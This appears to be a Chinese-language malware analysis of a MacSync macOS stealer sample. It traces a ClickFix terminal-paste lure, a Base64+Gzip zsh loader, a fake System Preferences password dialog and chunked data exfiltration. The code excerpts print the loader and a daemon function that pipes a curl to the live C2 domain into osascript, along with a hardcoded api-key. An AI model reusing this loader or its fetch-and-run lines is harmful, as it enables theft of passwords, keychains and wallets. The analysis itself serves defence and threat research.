# [sample] MacSync（bef7f2a7）2026-10-20 Stage1 Zsh 加载器与 tiftonroofing[.]com 同源 MaaS 窃密样本剖析

* **攻击类型**：密码框诱导（`macOS` `ClickFix` 终端粘贴投递 + `Base64+Gzip` 无文件 `zsh` 加载器 + 远端动态 `osascript` 假系统设置密码框窃密）
* **活跃时间与地区**：2026 年 10 月 20 日由 MalwareBazaar 捕获（2026 年 12 月 6 日分析归档）· 面向全球 `macOS` 桌面端用户（原始档案未披露具体受害国家、感染数量与涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacSync`
  * **载体与文件名**：`stage1_bef7f2a722bf.zsh`（`#!/bin/zsh` 23 行 Base64+Gzip Here-Doc 脚本，标签 `PAYLOAD_m109902004914320`，体积 `1,440` 字节）
  * **代码签名**：无签名纯文本脚本
  * **C2 与远程端点**：`http://tiftonroofing.com/dynamic?txd=b3433043648ae2e6cae272bd911ef1d0e66baf4dd0a8cd43e271793bd6465144`、`http://tiftonroofing.com/dynamic?txd=...&pwd=$1`、`http://tiftonroofing.com/gate?buildtxd=...&upload_id=...&chunk_index=...&total_chunks=...`
  * **硬编码认证凭据**：`api-key: 5190ef1733183a0dc63fb623357f56d6`
  * **本地暂存产物**：`/tmp/osalogging.zip`
  * **SHA-256 哈希**：`bef7f2a722bf846bc291fc68257e74e0a54384305d259160c607a9cd8daac958`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_bef7f2a722bf_bef7f2a722bf846bc291fc68257e74e0a54384305d259160c607a9cd8daac958.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_bef7f2a722bf846b.zsh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：`ClickFix` 终端粘贴诱导与无文件 `zsh` 装载

* **行为序列与强迫交互**：
  1. 攻击者通过仿冒网页或故障修复引导页面（`terminal_paste_lure` / `ClickFix` 投递模式），诱导受害者复制命令行并在 macOS Terminal 中粘贴执行 `stage1_bef7f2a722bf.zsh`。
  2. 脚本外层仅 `23` 行、体积 `1,440` 字节，将第二阶段窃密脚本通过 `Base64 + Gzip` 压缩后封装在 `PAYLOAD_m109902004914320` Here-Doc 块中（以 Gzip 魔数编码 `H4sIAK7q1WoA...` 开头）。
  3. 终端执行时通过 `base64 -D | gunzip` 直接在内存中解压并由 `eval "$d30830"` 执行，全程不将解码后的内层脚本写入磁盘。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 前端诱饵引导用户通过「复制指令 → 打开设备终端粘贴并按回车 → 输入设备密码确认」三步完成所谓的程序安装或组件修复。

![阶段 1 实景（同家族/同序列参考）：面向终端粘贴场景的命令行安装与密码确认引导页，深色终端窗口上叠系统确认弹窗](../../../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 2：标准输入输出静默化与 `tiftonroofing[.]com` 动态管道拉取

* **行为序列与强迫交互**：
  1. 解码展开的 `daemon_function()` 首先关闭并重定向标准输入、输出与错误流（`exec </dev/null`、`exec >/dev/null`、`exec 2>/dev/null`），同时以 `&` 转为后台异步运行并立即让前台脚本 `exit 0` 退出。
  2. 后台进程携带伪造 Chrome/Safari `User-Agent` 与硬编码 `api-key: 5190ef1733183a0dc63fb623357f56d6`，请求 `http://tiftonroofing.com/dynamic?txd=b3433043648ae2e6cae272bd911ef1d0e66baf4dd0a8cd43e271793bd6465144`（若传入口令参数 `$1` 则附带 `&pwd=$1`），并将服务端响应内容直接通过管道 `| osascript` 喂入系统脚本宿主执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（该阶段为后台静默网络管道拉取）。

#### 阶段 3：远端 `osascript` 假系统设置密码框弹出与输错重弹

* **行为序列与强迫交互**：
  1. 结合同源 `MacSync` 动态 `/dynamic` 管道逻辑，远端下发至 `osascript` 的 AppleScript 载荷负责在桌面前台弹出伪造的 `System Preferences` / 系统授权密码对话框，冒充系统或应用组件索取当前用户的 macOS 登录密码。
  2. 同家族 `MacSync` 弹窗交互中，初态可保留 `Cancel / OK` 伪双按钮或采用无取消单按钮设计，提交密码后调本地 `dscl` 核验；一旦用户留空、取消或输入虚假密码，弹窗即切换至报错状态并循环重弹，直至采集到有效系统口令（具体弹窗逐字文案取决于 C2 在野存活期下发的二阶段脚本）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 远端动态弹窗冒充 `System Preferences` 或系统授权组件，以「需要输入密码以允许更改并继续操作」诱导用户提交 macOS 登录密码；密码校验失败后显示重试提示并反复弹出。

![阶段 3 实景初态（同家族/同序列参考）：保留 Cancel / OK 伪双按钮的高仿系统授权弹窗参照](../../../../assets/samples/macos/ref_lab_objsee_coldroot_daemon_auth.png)

![阶段 3 实景报错重弹态（同家族/同序列参考）：验密失败后的递进报错提示框（Incorrect password. Please try again. (4/10)）](../../../../assets/samples/macos/ref_lab_datadog_syspref_pwd_retry_step2.png)

#### 阶段 4：数据打包 `/tmp/osalogging.zip` 与 `10 MB` 分片外传

* **行为序列与强迫交互**：
  1. 二阶段窃密脚本借助获取到的开机密码解锁钥匙串并收集浏览器凭据、加密钱包及系统敏感数据，全部写入 `/tmp/osalogging.zip`。
  2. 随后 `daemon_function()` 校验 `/tmp/osalogging.zip` 存在且非空后，计算文件总字节数并按 `10 MB`（`10 * 1024 * 1024`）分块，循环使用 `dd` 切片并通过 `curl -k -s -X PUT --data-binary @-` 上传至 `http://tiftonroofing.com/gate?buildtxd=...&upload_id=...&chunk_index=...&total_chunks=...`（每片最多重试 8 次）。
  3. 全部切片返回 HTTP `2xx` 后立即执行 `rm -f "/tmp/osalogging.zip"` 清理暂存归档文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（该阶段为后台分片上传清理流程）。

---

### 真实样本静态逆向与代码对抗特征

1. **外层 `1,440` 字节 `zsh` Here-Doc 包装（实测源码第 1–23 行）**：
   ```zsh
   #!/bin/zsh
   d30830=$(base64 -D <<'PAYLOAD_m109902004914320' | gunzip
   H4sIAK7q1WoAA91WW2/bNhR+9684VRVDasBIsmzZuahp0AVoUKQdkgYL1hUCLVI2YZnULHpx0va/
   ...
   PAYLOAD_m109902004914320
   )
   eval "$d30830"
   ```

2. **静态解压后的跨月份同源 `daemon_function()` 核心配置与分片协议**：
   ```zsh
   daemon_function() {
       exec </dev/null
       exec >/dev/null
       exec 2>/dev/null
       local domain="tiftonroofing.com"
       local token="b3433043648ae2e6cae272bd911ef1d0e66baf4dd0a8cd43e271793bd6465144"
       local api_key="5190ef1733183a0dc63fb623357f56d6"
       local file="/tmp/osalogging.zip"
       if [ $# -gt 0 ]; then
           curl -k -s --max-time 30 \
               -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36" \
               -H "api-key: $api_key" \
               "http://$domain/dynamic?txd=$token&pwd=$1" | osascript
       else
           curl -k -s --max-time 30 \
               -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36" \
               -H "api-key: $api_key" \
               "http://$domain/dynamic?txd=$token" | osascript
       fi
   ...
   ```
   除 `domain` 与 `token` 外，本样本的 `api_key`（`5190ef1733183a0dc63fb623357f56d6`）、`/dynamic` 管道架构与 `10 MB` 分片 `PUT /gate` 上传器均与 2026 年 9 月 `MacStealer`（`2a3a49a0`）及 2026 年 11 月 `MacSync` 样本完全同源，实证该 MaaS 脚本模板跨月持续复用。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部独立网页报告（本篇依据 MalwareBazaar 2026-10-20 捕获实样静态解码编写，相关事件背景见同目录下 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场.md`）。
* **真实下载样本**：
  * SHA-256：`bef7f2a722bf846bc291fc68257e74e0a54384305d259160c607a9cd8daac958`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacSync_bef7f2a722bf_bef7f2a722bf846bc291fc68257e74e0a54384305d259160c607a9cd8daac958.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacSync_bef7f2a722bf846b.zsh`
